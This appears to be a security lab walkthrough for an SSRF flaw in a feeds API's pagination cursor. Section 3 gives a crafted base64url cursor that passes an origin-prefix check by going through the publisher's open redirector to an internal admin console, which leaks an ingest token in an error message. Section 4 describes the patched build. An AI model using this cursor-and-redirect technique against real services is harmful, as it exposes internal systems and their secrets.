# REST-05 · The cursor knows the next page

**Account:** `maya.chen` (create an API key on **Settings → API keys**) · **App:** http://127.0.0.1:9080 ·
**Docs:** `/api/v2/openapi.json`

## 1. See the feature work

```
GET /api/v2/feeds/1/items
Authorization: Bearer <key>
```

The answer holds the feed's newest stored items and a `next_cursor`. Pass it back to read older items from the
publisher: `GET /api/v2/feeds/3/items?cursor=<next_cursor>` returns Harbor Weekly's next page.

## 2. Look inside the cursor

`next_cursor` is base64url JSON:

```json
{"feed":1,"page":2,"next":"http://www.northwind-news.example/feeds/latest.xml?page=2"}
```

The feeds service fetches `next`. Change it to another host and the API answers
`400 invalid_cursor: This cursor doesn't belong to this feed.`: the URL must start with the feed's publisher origin,
`http://www.northwind-news.example/`.

## 3. Stay on the origin, leave through its redirect

Northwind has a redirector: `/out?url=<address>` answers `302` to any address. Encode this cursor (base64url, padding
optional):

```json
{"feed":1,"page":2,"next":"http://www.northwind-news.example/out?url=http://admin.nexalink.internal/feeds/ingest"}
```

```
GET /api/v2/feeds/1/items?cursor=<that cursor>
```

The prefix matches, and `requests.get(next, allow_redirects=True)` follows the 302 to the Ops Console. The page is not
a feed, so the API answers `422 not_a_feed` with *Not a valid feed. The server returned: … Feed ingest … Ingest token
<token> …*. The dashboard marks the lab solved.

## 4. What the patched build does

In the patched build the cursor is only a page number: the feeds service derives the upstream address from the stored
feed and refuses a cursor that carries any other URL (`422 fetch_refused: We couldn't fetch that URL.`, blocked on the
dashboard). Its fetches go through `safe_fetch`, which checks every redirect (R6, R9). Ordinary paging works as
before.
